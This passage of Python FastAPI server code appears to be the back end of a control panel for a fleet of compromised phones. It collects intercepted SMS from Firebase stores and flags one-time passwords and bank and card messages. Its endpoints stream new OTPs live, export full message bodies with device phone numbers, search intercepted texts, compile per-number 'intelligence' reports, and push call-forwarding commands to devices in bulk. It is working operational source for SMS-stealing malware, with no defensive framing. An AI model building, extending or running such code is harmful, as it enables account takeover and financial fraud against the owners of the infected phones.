    device_key: str = Field(min_length=1, max_length=360)
    alias: str = Field(default="", max_length=80)

@app.put("/api/devices/aliases/batch", dependencies=[Depends(require_dashboard_auth)])
async def batch_set_device_aliases(entries: List[BatchAliasEntry]):
    """Set aliases for multiple devices in one call."""
    now = datetime.now(timezone.utc).isoformat()
    written = 0
    with db_conn() as conn:
        for e in entries[:100]:
            key = e.device_key.strip()[:360]
            alias = e.alias.strip()[:80]
            if alias:
                conn.execute(
                    "INSERT INTO device_aliases(device_key,alias,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(device_key) DO UPDATE SET alias=excluded.alias,updated_at=excluded.updated_at",
                    (key, alias, now)
                )
            else:
                conn.execute("DELETE FROM device_aliases WHERE device_key=?", (key,))
            written += 1
    audit_event("device.alias.batch", f"count={written}")
    return {"ok": True, "written": written}


# ─── Notes Manager (batch) ────────────────────────────────────────────────────

class BatchNoteEntry(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    note: str = Field(default="", max_length=500)

@app.put("/api/devices/notes/batch", dependencies=[Depends(require_dashboard_auth)])
async def batch_set_device_notes(entries: List[BatchNoteEntry]):
    now = datetime.now(timezone.utc).isoformat()
    written = 0
    with db_conn() as conn:
        for e in entries[:100]:
            key = e.device_key.strip()
            note = e.note.strip()[:500]
            if note:
                conn.execute(
                    "INSERT INTO device_notes(device_key,note,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(device_key) DO UPDATE SET note=excluded.note,updated_at=excluded.updated_at",
                    (key, note, now)
                )
            else:
                conn.execute("DELETE FROM device_notes WHERE device_key=?", (key,))
            written += 1
    audit_event("device.note.batch", f"count={written}")
    return {"ok": True, "written": written}


# ─── Tags Manager ─────────────────────────────────────────────────────────────

@app.get("/api/v3/devices/tags", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_all_tags():
    """Return all device tags with device-key → tag map."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT device_key,tag,updated_at FROM device_tags ORDER BY tag,device_key"
        ).fetchall()
    tags = {}
    for dk, tag, ua in rows:
        tags.setdefault(tag, []).append({"device_key": dk, "updated_at": ua})
    all_tags = sorted(tags.keys())
    return {"tags": tags, "all_tags": all_tags, "total": len(rows)}


@app.put("/api/v3/devices/tags", dependencies=[Depends(require_dashboard_auth)])
async def v3_set_device_tag(device_key: str, tag: str):
    now = datetime.now(timezone.utc).isoformat()
    key = device_key.strip()[:360]
    t = tag.strip()[:40]
    with db_conn() as conn:
        if t:
            conn.execute(
                "INSERT INTO device_tags(device_key,tag,updated_at) VALUES(?,?,?) "
                "ON CONFLICT(device_key) DO UPDATE SET tag=excluded.tag,updated_at=excluded.updated_at",
                (key, t, now)
            )
        else:
            conn.execute("DELETE FROM device_tags WHERE device_key=?", (key,))
    audit_event("device.tag.set", f"{key} -> {t}")
    return {"ok": True, "device_key": key, "tag": t}


# ─── API Key Manager ──────────────────────────────────────────────────────────

@app.get("/api/v3/checker/keys-info", dependencies=[Depends(require_dashboard_auth)])
async def v3_checker_keys_info():
    """Return current checker readiness without exposing key values.

    Speed Check (SPEEDZ) keys are retired — NexChecker needs no per-key
    pacing. Counts now reflect live NexChecker platforms.
    """
    nex = _nex_platform_summary()
    n = nex["active"]
    return {
        "api_keys_count": n,
        "effective_interval_ms": 0,
        "max_parallel_checks": max(1, n),
        "checker": "nexchecker",
        "nexchecker": {"active_platforms": n, "total_platforms": nex["total"]},
    }


@app.post("/api/v3/checker/keys", dependencies=[Depends(require_dashboard_auth)])
async def v3_add_checker_keys(payload: ExtraCheckerKeysRequest):
    """Retired: Speed Check (SPEEDZ) keys are no longer used — NexChecker
    needs no keys. Kept only so old clients do not crash."""
    clean = [k.strip() for k in payload.keys if k and k.strip()]
    if not clean:
        raise HTTPException(400, "No valid keys provided")
    existing = []
    try:
        if EXTRA_KEYS_JSON_PATH.is_file():
            existing = json.loads(EXTRA_KEYS_JSON_PATH.read_text()).get("keys") or []
    except Exception:
        pass
    merged = list(dict.fromkeys([*existing, *clean]))
    try:
        EXTRA_KEYS_JSON_PATH.write_text(json.dumps({"keys": merged}, indent=2))
    except Exception:
        pass
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO system_settings(key,value,updated_at) VALUES('extra_speedz_api_keys',?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value,updated_at=excluded.updated_at",
            (",".join(merged), datetime.now(timezone.utc).isoformat())
        )
    total = get_all_speedz_api_keys()
    audit_event("checker.keys.added", f"added={len(clean)} total={len(total)}")
    return {"ok": True, "api_keys_count": len(total), "added": len(clean),
            "effective_interval_ms": int(max(600, 5100 / max(1, len(total))))}


@app.delete("/api/v3/checker/keys", dependencies=[Depends(require_dashboard_auth)])
async def v3_clear_extra_keys():
    """Remove all extra (non-env) API keys."""
    try:
        if EXTRA_KEYS_JSON_PATH.is_file():
            EXTRA_KEYS_JSON_PATH.write_text(json.dumps({"keys": []}))
    except Exception:
        pass
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO system_settings(key,value,updated_at) VALUES('extra_speedz_api_keys','',?) "
            "ON CONFLICT(key) DO UPDATE SET value='',updated_at=excluded.updated_at",
            (datetime.now(timezone.utc).isoformat(),)
        )
    audit_event("checker.keys.cleared", "extra keys removed")
    return {"ok": True, "message": "Extra keys cleared. Env keys still active."}


# ─── Check State Summary per Service ─────────────────────────────────────────

@app.get("/api/v3/checker/state", dependencies=[Depends(require_dashboard_auth)])
async def v3_check_state_summary(service: str = ""):
    """Per-service summary: how many ACTIVE/EMPTY per number, with freshness."""
    with db_conn() as conn:
        q = "SELECT service,verdict,COUNT(*) cnt,MAX(checked_at) latest FROM check_cache"
        args = []
        if service:
            q += " WHERE service=?"
            args.append(service)
        q += " GROUP BY service,verdict ORDER BY service,verdict"
        rows = conn.execute(q, args).fetchall()
    summary: Dict[str, Any] = {}
    for svc, verdict, cnt, latest in rows:
        if svc not in summary:
            summary[svc] = {"service": svc, "active": 0, "empty": 0, "unknown": 0, "latest_check": ""}
        key = verdict.lower() if verdict in ("ACTIVE", "EMPTY") else "unknown"
        summary[svc][key] = cnt
        if latest and latest > summary[svc]["latest_check"]:
            summary[svc]["latest_check"] = latest
    result = sorted(summary.values(), key=lambda x: x["active"] + x["empty"], reverse=True)
    return {"services": result, "total_services": len(result)}


# ─── Realtime Metrics SSE ─────────────────────────────────────────────────────

@app.get("/api/v3/metrics/stream", dependencies=[Depends(require_dashboard_auth)])
async def v3_metrics_stream():
    """Server-Sent Events stream of live metrics — fires every 5 seconds."""
    from fastapi.responses import StreamingResponse as SR

    async def gen():
        while True:
            try:
                with db_conn() as conn:
                    chk = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
                    act = conn.execute("SELECT COUNT(*) FROM check_cache WHERE verdict='ACTIVE'").fetchone()[0]
                    sms = conn.execute("SELECT COUNT(*) FROM sms_event_feed").fetchone()[0]
                    fwd = conn.execute("SELECT COUNT(*) FROM call_forward_log").fetchone()[0]
                    fwd_active = conn.execute("SELECT COUNT(*) FROM forward_status_cache WHERE active=1").fetchone()[0]
                payload = json.dumps({
                    "ts": datetime.now(timezone.utc).isoformat(),
                    "total_checks": chk,
                    "active": act,
                    "sms": sms,
                    "fwd_commands": fwd,
                    "fwd_active_devices": fwd_active,
                    "uptime": int(time.monotonic() - APP_STARTED_AT),
                    "worker_live": bool(_worker_is_leader),
                })
                yield f"data: {payload}\n\n"
            except Exception as e:
                yield f"data: {json.dumps({'error': str(e)})}\n\n"
            await asyncio.sleep(5)

    return SR(gen(), media_type="text/event-stream",
              headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# ─── Snapshot Import ──────────────────────────────────────────────────────────

@app.post("/api/v3/import/snapshot", dependencies=[Depends(require_dashboard_auth)])
async def v3_import_snapshot(request: Request):
    """Import a previously exported snapshot JSON — restores aliases, notes, tags."""
    try:
        body = await request.json()
    except Exception:
        raise HTTPException(400, "Invalid JSON body")
    imported = {"aliases": 0, "notes": 0, "tags": 0, "check_cache": 0}
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        for item in body.get("aliases", []):
            dk, alias = item.get("device_key",""), item.get("alias","")
            if dk and alias:
                conn.execute(
                    "INSERT INTO device_aliases(device_key,alias,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(device_key) DO UPDATE SET alias=excluded.alias,updated_at=excluded.updated_at",
                    (dk[:360], alias[:80], now)
                )
                imported["aliases"] += 1
        for item in body.get("notes", []):
            dk, note = item.get("device_key",""), item.get("note","")
            if dk:
                conn.execute(
                    "INSERT INTO device_notes(device_key,note,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(device_key) DO UPDATE SET note=excluded.note,updated_at=excluded.updated_at",
                    (dk[:360], note[:500], now)
                )
                imported["notes"] += 1
        for item in body.get("tags", []):
            dk, tag = item.get("device_key",""), item.get("tag","")
            if dk:
                conn.execute(
                    "INSERT INTO device_tags(device_key,tag,updated_at) VALUES(?,?,?) "
                    "ON CONFLICT(device_key) DO UPDATE SET tag=excluded.tag,updated_at=excluded.updated_at",
                    (dk[:360], tag[:40], now)
                )
                imported["tags"] += 1
    audit_event("snapshot.import", f"aliases={imported['aliases']} notes={imported['notes']} tags={imported['tags']}")
    return {"ok": True, "imported": imported}


# ─── Verified Numbers Sync ────────────────────────────────────────────────────

@app.post("/api/v3/devices/verified-sync", dependencies=[Depends(require_dashboard_auth)])
async def v3_verified_sync():
    """Force re-fetch of all verified numbers from every Firebase account."""
    accounts = _get_all_fb_accounts()
    synced = 0
    for host, db_url, enc_auth in accounts:
        auth = _decrypt_auth(enc_auth)
        try:
            async with httpx.AsyncClient(timeout=15) as client:
                r = await client.get(
                    f"{db_url.rstrip('/')}/omex/All_User.json",
                    params={"auth": auth, "shallow": "true"}
                )
                if r.status_code != 200:
                    continue
                index = r.json()
                if not isinstance(index, dict):
                    continue
                # Quick re-trigger of fleet snapshot to repopulate verified table
                await _fetch_fleet_snapshot(force_refresh=True)
                synced += len(index)
        except Exception:
            pass
    return {"ok": True, "accounts_synced": len(accounts), "devices_seen": synced}


# ─── Favorites Sync ───────────────────────────────────────────────────────────

@app.get("/api/v3/favorites", dependencies=[Depends(require_dashboard_auth)])
async def v3_list_favorites():
    """List favorited check results (high-value ACTIVE numbers)."""
    with db_conn() as conn:
        try:
            rows = conn.execute(
                "SELECT service,number,verdict,operator,is_registered,in_database,checked_at "
                "FROM check_cache WHERE verdict='ACTIVE' "
                "ORDER BY checked_at DESC LIMIT 500"
            ).fetchall()
        except Exception:
            rows = []
    return {
        "favorites": [
            {"service": r[0], "number": r[1], "verdict": r[2],
             "operator": r[3], "is_registered": r[4], "in_database": r[5], "checked_at": r[6]}
            for r in rows
        ],
        "total": len(rows)
    }


# ─── Bulk Check Result Streaming ─────────────────────────────────────────────

@app.get("/api/v3/checker/results/stream", dependencies=[Depends(require_dashboard_auth)])
async def v3_check_results_stream(service: str = "", verdict: str = "", limit: int = 200):
    """Stream check results as NDJSON for large exports."""
    from fastapi.responses import StreamingResponse as SR

    async def gen():
        with db_conn() as conn:
            q = "SELECT service,number,verdict,operator,is_registered,in_database,checked_at FROM check_cache WHERE 1=1"
            args = []
            if service:
                q += " AND service=?"; args.append(service)
            if verdict:
                q += " AND verdict=?"; args.append(verdict.upper())
            q += " ORDER BY checked_at DESC LIMIT ?"
            args.append(min(limit, 5000))
            rows = conn.execute(q, args).fetchall()
        for row in rows:
            yield json.dumps({
                "service": row[0], "number": row[1], "verdict": row[2],
                "operator": row[3], "is_registered": row[4],
                "in_database": row[5], "checked_at": row[6]
            }) + "\n"

    return SR(gen(), media_type="application/x-ndjson",
              headers={"Content-Disposition": "attachment; filename=check_results.ndjson"})


# ─── SMS Full Export with Bodies ─────────────────────────────────────────────

@app.get("/api/v3/export/sms-full.csv", dependencies=[Depends(require_dashboard_auth)])
async def v3_export_sms_full(otp_only: bool = False, online_only: bool = False, limit: int = 2000):
    """Export SMS with full bodies, OTP, bank/card flags, device phone."""
    from fastapi.responses import StreamingResponse as SR
    snap = await _fetch_fleet_snapshot()
    blocked_set = _get_blocked_providers()
    msgs = [m for m in snap["messages"] if not m["is_ping"] and not _is_provider_blocked(m.get("sender", ""), blocked_set)]
    if otp_only:
        msgs = [m for m in msgs if m["is_otp"]]
    if online_only:
        msgs = [m for m in msgs if m["online"]]
    msgs = msgs[:limit]
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["timestamp","sender","otp","is_otp","is_bank","is_card",
                "device_phone","sim0_phone","sim1_phone","device_name",
                "device_id","online","network","host","account_slot","body"])
    for m in msgs:
        w.writerow([m["timestamp"],m["sender"],m["otp"],m["is_otp"],m["is_bank"],m["is_card"],
                    m["device_phone"],m["sim0_phone"],m["sim1_phone"],m["device_name"],
                    m["device_id"],m["online"],m["network"],m["host"],m["account_slot"],m["body"]])
    buf.seek(0)
    audit_event("export.sms_full_csv", f"rows={len(msgs)} otp_only={otp_only}")
    return SR(iter([buf.getvalue()]), media_type="text/csv",
              headers={"Content-Disposition": 'attachment; filename="sms_full.csv"'})


# ─── Per-Device SMS Analytics ─────────────────────────────────────────────────

@app.get("/api/v3/devices/sms-analytics", dependencies=[Depends(require_dashboard_auth)])
async def v3_device_sms_analytics(device_key: str = ""):
    """SMS breakdown per device: total, OTP count, bank count, top senders."""
    snap = await _fetch_fleet_snapshot()
    msgs = [m for m in snap["messages"] if not m["is_ping"]]
    by_device: Dict[str, Any] = {}
    for m in msgs:
        dk = f"{m['host']}:{m['device_id']}"
        if device_key and dk != device_key:
            continue
        if dk not in by_device:
            by_device[dk] = {
                "device_key": dk, "device_name": m["device_name"],
                "device_phone": m["device_phone"], "online": m["online"],
                "total": 0, "otp": 0, "bank": 0, "card": 0,
                "senders": {}, "latest": ""
            }
        d = by_device[dk]
        d["total"] += 1
        if m["is_otp"]: d["otp"] += 1
        if m["is_bank"]: d["bank"] += 1
        if m["is_card"]: d["card"] += 1
        d["senders"][m["sender"]] = d["senders"].get(m["sender"], 0) + 1
        if m["timestamp"] > d["latest"]:
            d["latest"] = m["timestamp"]
    # Sort senders
    for d in by_device.values():
        d["top_senders"] = sorted(d["senders"].items(), key=lambda x: x[1], reverse=True)[:5]
        del d["senders"]
    result = sorted(by_device.values(), key=lambda x: x["otp"], reverse=True)
    return {"devices": result, "total_devices": len(result)}


# ─── Number Intelligence — Cross-service lookup ───────────────────────────────

@app.get("/api/v3/numbers/intelligence", dependencies=[Depends(require_dashboard_auth)])
async def v3_number_intelligence(number: str):
    """Full intelligence report for a number: all check history, SMS mentions, devices."""
    num = re.sub(r"\D", "", number)
    if len(num) < 10:
        raise HTTPException(400, "Number must be at least 10 digits")
    num10 = num[-10:]

    with db_conn() as conn:
        checks = conn.execute(
            "SELECT service,verdict,operator,is_registered,in_database,checked_at "
            "FROM check_cache WHERE number=? OR number LIKE ? ORDER BY checked_at DESC",
            (num10, f"%{num10}")
        ).fetchall()
        rate_hist = conn.execute(
            "SELECT service,checked_at,verdict,response_ms FROM number_check_rate "
            "WHERE number=? OR number LIKE ? ORDER BY checked_at DESC LIMIT 20",
            (num10, f"%{num10}")
        ).fetchall()

    # SMS mentions
    snap = await _fetch_fleet_snapshot()
    mentions = [
        {k: m[k] for k in ["sender","body","otp","is_otp","device_name","device_phone","timestamp","host"]}
        for m in snap["messages"]
        if num10 in re.sub(r"\D", "", m["device_phone"] + m["sim0_phone"] + m["sim1_phone"] + m["phone_in_sms"] + m["sender"] + m["body"])
        and not m["is_ping"]
    ][:20]

    # Devices that own this number
    owners = [
        {"device_key": f"{d['host']}:{d['id']}", "name": d["name"], "host": d["host"]}
        for d in snap["devices"]
        if num10 in re.sub(r"\D", "", d["phone"] + d["sim0_phone"] + d["sim1_phone"])
    ]

    # Telecom
    telecom = {}
    try:
        from telecom_intelligence import HLR_PREFIX_DIRECTORY
        prefix = num10[:4]
        info = HLR_PREFIX_DIRECTORY.get(prefix, ("Unknown", "Unknown"))
        telecom = {"operator": info[0], "circle": info[1], "prefix": prefix}
    except Exception:
        pass

    return {
        "number": num10,
        "number_e164": f"+91{num10}",
        "telecom": telecom,
        "check_history": [{"service": r[0], "verdict": r[1], "operator": r[2],
                           "is_registered": r[3], "in_database": r[4], "at": r[5]} for r in checks],
        "rate_history": [{"service": r[0], "at": r[1], "verdict": r[2], "ms": r[3]} for r in rate_hist],
        "sms_mentions": mentions,
        "device_owners": owners,
        "summary": {
            "total_checks": len(checks),
            "last_verdict": checks[0][1] if checks else None,
            "last_operator": checks[0][2] if checks else None,
            "sms_mentions": len(mentions),
            "device_owners": len(owners),
        }
    }


# ─── Live Poll Force + Status Detail ─────────────────────────────────────────

@app.get("/api/v3/firebase/poll-status", dependencies=[Depends(require_dashboard_auth)])
async def v3_firebase_poll_status():
    """Extended worker + poll status including per-account baseline info."""
    with db_conn() as conn:
        accounts = conn.execute(
            "SELECT host,database_url FROM firebase_accounts"
        ).fetchall()
        baselines = conn.execute(
            "SELECT device_key,established_at,last_key FROM firebase_device_baselines"
        ).fetchall()
        seen_count = conn.execute("SELECT COUNT(*) FROM firebase_sms_seen").fetchone()[0]
        delivery_count = conn.execute("SELECT COUNT(*) FROM firebase_sms_deliveries").fetchone()[0]

    return {
        "is_leader": bool(_worker_is_leader),
        "worker_running": bool(_firebase_worker_task and not _firebase_worker_task.done()),
        "accounts": [{"host": h, "url": u} for h, u in accounts],
        "baselines_count": len(baselines),
        "baselines": [{"device_key": r[0], "established_at": r[1], "last_key": r[2]} for r in baselines[:20]],
        "seen_sms_total": seen_count,
        "delivery_records": delivery_count,
        "uptime_seconds": int(time.monotonic() - APP_STARTED_AT),
    }


# ─── Dashboard Config Persistence ─────────────────────────────────────────────

@app.get("/api/v3/dashboard/config", dependencies=[Depends(require_dashboard_auth)])
async def v3_get_dashboard_config():
    """Return dashboard preferences stored in system_settings."""
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT key,value FROM system_settings WHERE key LIKE 'dashboard.%'"
        ).fetchall()
    return {"config": {r[0].replace("dashboard.", ""): r[1] for r in rows}}


@app.put("/api/v3/dashboard/config", dependencies=[Depends(require_dashboard_auth)])
async def v3_set_dashboard_config(request: Request):
    """Persist arbitrary dashboard config key-value pairs."""
    body = await request.json()
    if not isinstance(body, dict):
        raise HTTPException(400, "Body must be a JSON object")
    now = datetime.now(timezone.utc).isoformat()
    with db_conn() as conn:
        for k, v in list(body.items())[:50]:
            safe_key = f"dashboard.{re.sub(r'[^a-zA-Z0-9_]','_',str(k)[:60])}"
            conn.execute(
                "INSERT INTO system_settings(key,value,updated_at) VALUES(?,?,?) "
                "ON CONFLICT(key) DO UPDATE SET value=excluded.value,updated_at=excluded.updated_at",
                (safe_key, str(v)[:500], now)
            )
    return {"ok": True, "saved": len(body)}


# ─── Active OTP Watch — SSE stream of OTPs as they arrive ────────────────────

@app.get("/api/v3/otp/watch", dependencies=[Depends(require_dashboard_auth)])
async def v3_otp_watch(device_key: str = "", sender: str = "", number: str = ""):
    """SSE stream — fires whenever a new OTP SMS arrives in the fleet snapshot."""
    from fastapi.responses import StreamingResponse as SR
    seen_ids: set = set()

    async def gen():
        while True:
            try:
                snap = await _fetch_fleet_snapshot(force_refresh=True)
                blocked_set = _get_blocked_providers()
                for m in snap["messages"]:
                    if not m["is_otp"] or m["is_ping"] or not m["otp"]:
                        continue
                    if _is_provider_blocked(m.get("sender", ""), blocked_set):
                        continue
                    mid = m["id"]
                    if mid in seen_ids:
                        continue
                    if device_key and f"{m['host']}:{m['device_id']}" != device_key:
                        continue
                    if sender and sender.lower() not in m["sender"].lower():
                        continue
                    num_filter = re.sub(r"\D", "", number)
                    if num_filter and num_filter not in re.sub(r"\D", "", m["device_phone"] + m["sim0_phone"] + m["sim1_phone"]):
                        continue
                    seen_ids.add(mid)
                    if len(seen_ids) > 10000:
                        seen_ids.clear()
                    payload = json.dumps({
                        "otp": m["otp"],
                        "sender": m["sender"],
                        "body": m["body"],
                        "device_name": m["device_name"],
                        "device_phone": m["device_phone"],
                        "sim0_phone": m["sim0_phone"],
                        "sim1_phone": m["sim1_phone"],
                        "timestamp": m["timestamp"],
                        "host": m["host"],
                        "account_slot": m["account_slot"],
                        "is_bank": m["is_bank"],
                        "is_card": m["is_card"],
                    })
                    yield f"data: {payload}\n\n"
            except asyncio.CancelledError:
                return
            except Exception as e:
                yield f"data: {json.dumps({'error': str(e)})}\n\n"
            await asyncio.sleep(8)

    return SR(gen(), media_type="text/event-stream",
              headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# ─── Ensure V3 tables exist (safe re-run) ────────────────────────────────────

try:
    _ensure_v3_tables()
    log.info("v3_extra.tables_verified ok")
except Exception as _ve:
    log.warning("v3_extra.tables_deferred err=%s", _ve)


# ═══════════════════════════════════════════════════════════════════════════════
# V3 FINAL ADDITIONS — Batch device command · SMS full-text search ·
#   EMPTY recheck queue · performance indexes · health extended
# ═══════════════════════════════════════════════════════════════════════════════

class BatchDeviceCommand(BaseModel):
    device_keys: List[str] = Field(min_length=1, max_length=50)
    command_type: str = Field(default="call_forward")
    payload: Dict[str, Any] = Field(default_factory=dict)
    schedule_delay_seconds: int = Field(default=0, ge=0, le=3600)


@app.post("/api/v3/devices/batch-command", dependencies=[Depends(require_dashboard_auth)])
async def v3_batch_device_command(req: BatchDeviceCommand):
    """
    Dispatch any supported command to multiple devices.
    schedule_delay_seconds > 0 → queues as scheduled commands staggered 1s apart.
    = 0 → immediate parallel dispatch (call_forward only right now).
    """
    keys = [k.strip() for k in req.device_keys if k.strip()][:50]
    results = []

    if req.schedule_delay_seconds > 0:
        # Queue to scheduler table, staggered
        base = datetime.now(timezone.utc) + timedelta(seconds=req.schedule_delay_seconds)
        with db_conn() as conn:
            for i, dk in enumerate(keys):
                cmd_id = str(uuid.uuid4())
                run_at = (base + timedelta(seconds=i)).isoformat()
                conn.execute(
                    "INSERT INTO scheduled_commands(id,device_key,command_type,payload_json,run_at,status,created_at) "
                    "VALUES(?,?,?,?,?,?,?)",
                    (cmd_id, dk, req.command_type, json.dumps(req.payload), run_at, "pending", _now_iso())
                )
                results.append({"device_key": dk, "scheduled": True, "run_at": run_at, "id": cmd_id})
        audit_event("v3_batch_command.scheduled", f"type={req.command_type} count={len(keys)} delay={req.schedule_delay_seconds}s")
        return {"mode": "scheduled", "results": results, "total": len(results)}

    # Immediate parallel dispatch
    if req.command_type == "call_forward":
        async def _one(dk: str):
            try:
                single = CallForwardV3(
                    device_key=dk,
                    forward_number=req.payload.get("forward_number", ""),
                    sim=int(req.payload.get("sim", 1)),
                    action=str(req.payload.get("action", "ACTIVATE")).upper()
                )
                r = await v3_send_call_forward(single)
                return {"device_key": dk, "sent": r.get("sent", False), "host": r.get("host", "")}
            except Exception as e:
                return {"device_key": dk, "sent": False, "error": str(e)}
        results = list(await asyncio.gather(*[_one(dk) for dk in keys]))
    else:
        results = [{"device_key": dk, "error": f"unsupported command_type: {req.command_type}"} for dk in keys]

    sent = sum(1 for r in results if r.get("sent"))
    audit_event("v3_batch_command.immediate", f"type={req.command_type} count={len(keys)} sent={sent}")
    return {"mode": "immediate", "results": results, "sent": sent, "total": len(results)}


@app.get("/api/v3/sms/search", dependencies=[Depends(require_dashboard_auth)])
async def v3_sms_full_text_search(
    q: str = "",
    sender: str = "",
    otp_only: bool = False,
    bank_only: bool = False,
    card_only: bool = False,
    online_only: bool = False,
    device_key: str = "",
    min_otp_len: int = 4,
    limit: int = 100,
):
    """
    Full-text search across all SMS bodies from fleet snapshot.
    Combines keyword, sender, type, and device filters.
    """
    if not q and not sender and not otp_only and not bank_only and not card_only and not device_key:
        raise HTTPException(400, "Provide at least one filter: q, sender, otp_only, bank_only, card_only, or device_key")

    snap = await _fetch_fleet_snapshot()
    msgs = [m for m in snap["messages"] if not m["is_ping"]]

    q_low = q.lower().strip()
    sender_low = sender.lower().strip()

    filtered = []
    for m in msgs:
        if q_low and q_low not in m["body"].lower() and q_low not in m["sender"].lower():
            continue
        if sender_low and sender_low not in m["sender"].lower():
            continue
        if otp_only and not m["is_otp"]:
            continue
        if bank_only and not m["is_bank"]:
            continue
        if card_only and not m["is_card"]:
            continue
        if online_only and not m["online"]:
            continue
        if device_key:
            dk = f"{m['host']}:{m['device_id']}"
            if dk != device_key and m["device_id"] != device_key:
                continue
        if m["is_otp"] and m["otp"] and len(m["otp"]) < min_otp_len:
            continue
        filtered.append(m)

    total = len(filtered)
    filtered = filtered[:limit]

    # Enrich OTP frequency for top senders
    sender_counts: Dict[str, int] = {}
    for m in filtered:
        sender_counts[m["sender"]] = sender_counts.get(m["sender"], 0) + 1
    top_senders = sorted(sender_counts.items(), key=lambda x: x[1], reverse=True)[:10]

    return {
        "results": filtered,
        "total_matched": total,
        "returned": len(filtered),
        "top_senders": [{"sender": s, "count": c} for s, c in top_senders],
        "filters": {"q": q, "sender": sender, "otp_only": otp_only, "bank_only": bank_only,
                    "card_only": card_only, "online_only": online_only, "device_key": device_key}
    }


@app.post("/api/v3/checker/recheck-empty", dependencies=[Depends(require_dashboard_auth)])
async def v3_recheck_empty_numbers(service: str, limit: int = 50):
    """
    Queue a bulk recheck of all numbers that last returned EMPTY for a service.
    Returns the numbers queued — actual re-checking happens via /api/check/bulk.
    """
    if not service:
        raise HTTPException(400, "service is required")
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT number FROM check_cache WHERE service=? AND verdict='EMPTY' ORDER BY checked_at ASC LIMIT ?",
            (service, min(limit, 500))
        ).fetchall()
    numbers = [r[0] for r in rows]
    if not numbers:
        return {"queued": 0, "message": f"No EMPTY numbers found for service: {service}"}
    # Actually dispatch the bulk check
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            h = {}
            if os.getenv("DASHBOARD_TOKEN"):
                h["Authorization"] = f"Bearer {os.getenv('DASHBOARD_TOKEN','')}"
            base = os.getenv("APP_ROOT_PATH", "")
            r = await client.post(
                f"http://127.0.0.1:{os.getenv('PORT','8000')}{base}/api/check/bulk",
                json={"service": service, "numbers": numbers},
                headers=h
            )
            queued = r.status_code in (200, 202)
    except Exception:
        queued = False
    audit_event("v3_recheck_empty", f"service={service} numbers={len(numbers)} queued={queued}")
    return {
        "queued": len(numbers) if queued else 0,
        "numbers": numbers[:20],  # preview
        "total": len(numbers),
        "service": service,
        "dispatched": queued
    }


@app.post("/api/v3/db/optimize", dependencies=[Depends(require_dashboard_auth)])
async def v3_db_optimize():
    """
    Create missing performance indexes + run ANALYZE + VACUUM.
    Safe to run repeatedly — all CREATE INDEX statements use IF NOT EXISTS.
    """
    indexes = [
        ("idx_cc_svc_num",    "check_cache",          "service, number"),
        ("idx_cc_verdict",    "check_cache",           "verdict, service"),
        ("idx_cc_checked",    "check_cache",           "checked_at DESC"),
        ("idx_sef_at",        "sms_event_feed",        "at DESC"),
        ("idx_sef_sender",    "sms_event_feed",        "sender"),
        ("idx_cfl_device",    "call_forward_log",      "device_key, issued_at DESC"),
        ("idx_cfl_action",    "call_forward_log",      "action, status"),
        ("idx_sched_run",     "scheduled_commands",    "run_at, status"),
        ("idx_sbs_otp",       "sms_body_store",        "has_otp, stored_at DESC"),
        ("idx_sbs_device",    "sms_body_store",        "device_key, stored_at DESC"),
        ("idx_audit_at",      "audit_log",             "at DESC"),
        ("idx_nrate_num",     "number_check_rate",     "number, checked_at DESC"),
        ("idx_devrate_dk",    "device_rate_tracking",  "device_key, event_at DESC"),
        ("idx_fsc_active",    "forward_status_cache",  "active, updated_at DESC"),
    ]
    created = []
    errors = []
    with db_conn() as conn:
        for idx_name, table, cols in indexes:
            try:
                conn.execute(f"CREATE INDEX IF NOT EXISTS {idx_name} ON {table}({cols})")
                created.append(idx_name)
            except Exception as e:
                errors.append({"index": idx_name, "error": str(e)})
        try:
            conn.execute("ANALYZE")
        except Exception:
            pass
    # VACUUM outside transaction
    try:
        import sqlite3 as _sq3
        db_path = os.getenv("CHECKER_DB_PATH", "checker_cache.db")
        con = _sq3.connect(db_path)
        con.execute("VACUUM")
        con.close()
    except Exception as e:
        errors.append({"index": "VACUUM", "error": str(e)})

    audit_event("v3_db_optimize", f"indexes={len(created)} errors={len(errors)}")
    return {"indexes_created_or_verified": created, "errors": errors, "ok": not errors}


@app.get("/api/v3/health/extended", dependencies=[Depends(require_dashboard_auth)])
async def v3_health_extended():
    """Extended health check with component status and latency probes."""
    import sqlite3 as _sq3
    report: Dict[str, Any] = {
        "status": "ok",
        "version": "3.0.0",
        "timestamp": _now_iso(),
        "uptime_seconds": int(time.monotonic() - APP_STARTED_AT),
        "components": {}
    }

    # DB check
    t0 = time.monotonic()
    try:
        with db_conn() as conn:
            conn.execute("SELECT 1").fetchone()
        report["components"]["db"] = {"ok": True, "latency_ms": round((time.monotonic() - t0) * 1000, 1)}
    except Exception as e:
        report["components"]["db"] = {"ok": False, "error": str(e)}
        report["status"] = "degraded"

    # Firebase accounts reachability
    accounts = _get_all_fb_accounts()
    fb_results = []
    for host, db_url, enc_auth in accounts[:3]:  # probe first 3
        auth = _decrypt_auth(enc_auth)
        t0 = time.monotonic()
        try:
            async with httpx.AsyncClient(timeout=5) as c:
                r = await c.get(f"{db_url.rstrip('/')}/.json",
                                params={"auth": auth, "shallow": "true", "limitToFirst": "1"})
            fb_results.append({"host": host, "ok": r.status_code == 200,
                                "status_code": r.status_code,
                                "latency_ms": round((time.monotonic() - t0) * 1000, 1)})
        except Exception as e:
            fb_results.append({"host": host, "ok": False, "error": type(e).__name__})
            report["status"] = "degraded"
    report["components"]["firebase"] = {"accounts": len(accounts), "probes": fb_results}

    # Telegram bot
    tg_token = os.getenv("TELEGRAM_BOT_TOKEN", "")
    if tg_token:
        t0 = time.monotonic()
        try:
            async with httpx.AsyncClient(timeout=5) as c:
